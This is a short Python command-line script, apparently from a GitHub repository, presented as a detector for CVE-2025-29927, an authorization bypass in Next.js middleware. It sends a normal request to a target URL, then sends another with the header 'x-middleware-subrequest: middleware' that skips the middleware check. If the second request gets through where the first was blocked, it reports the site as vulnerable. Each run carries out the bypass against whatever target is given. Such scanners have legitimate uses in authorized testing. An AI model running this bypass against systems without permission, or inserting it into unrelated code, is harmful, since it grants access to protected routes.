#!/usr/bin/env python

import requests
from colorama import init, Fore, Style
import argparse

init()

def green(text):
    print(Fore.GREEN + text + Style.RESET_ALL)

def red(text):
    print(Fore.RED + text + Style.RESET_ALL)

def cyan(text):     
    print(Fore.CYAN + text + Style.RESET_ALL)

def filter_code(b_code, mw_code):
    if b_code == 200 and mw_code == 200:
        green(f"Basic request: {b_code}\nMW request: {mw_code}\n")
        red('NOT vulnerable - Public Route\n')
    
    elif b_code and mw_code != 200:
        red(f"Basic request: {b_code}")
        red(f"MW request: {mw_code}\n")

        red(f'NOT vulnerable - The Middleware not work here\n')

    elif b_code != 200 and mw_code == 200:
        red(f"Basic request: {b_code}")
        green(f"MW request: {mw_code}\n")

        green('IS VULNERABLE - Basic Request have been blocked, but we can bypass him!\n')
    
    else:
        cyan(f'WTF is this: \n\nBasic request: {b_code}\nMW request: {mw_code}\n')

def get_statuscode(target, middle=False):
    header = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
        'Accept-Language': 'pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7',
        'Accept-Encoding': 'gzip, deflate, br',
        'Connection': 'keep-alive',
        'Cache-Control': 'max-age=0',
        'Upgrade-Insecure-Requests': '1',
        'Sec-Fetch-Dest': 'document',
        'Sec-Fetch-Mode': 'navigate',
        'Sec-Fetch-Site': 'none',
        'Sec-Fetch-User': '?1',
    }

    if  not middle:
        req = requests.get(target, headers=header, allow_redirects=True)
        return int(req.status_code)
        
    else:
        header['X-Frame-Options'] = 'ALLOWALL'
        header['Access-Control-Allow-Credentials'] = 'true'
        header['Access-Control-Allow-Headers'] = '*'
        header['Access-Control-Allow-Methods'] = '*'
        header['Access-Control-Allow-Origin'] = '*'

        header['x-middleware-subrequest'] = 'middleware'

        req = requests.get(target, headers=header, allow_redirects=True)
        return int(req.status_code)

def main():
    try:
        parser = argparse.ArgumentParser(prog='middleforce', description='A simple script to detect CVE-2025-29927 (Middleware Next.js)', formatter_class=argparse.RawDescriptionHelpFormatter, epilog='''
Examples:
    python3 middleforce.py -t http://example.com/api/dashboard
''')
        parser.add_argument('--target', '-t', type=str, help='URL target', required=True)
        args = parser.parse_args()

    except Exception as e:
        print(e)
    
    url = args.target

    cyan('\n[*] Connecting...')

    basic_resp = get_statuscode(url, middle=False)
    mw_resp = get_statuscode(url, middle=True)

    cyan('[*] Getting response...\n')

    filter_code(b_code=basic_resp, mw_code=mw_resp)

if __name__ == "__main__":
    main()
    cyan('github.com/diogolourencodev\n')
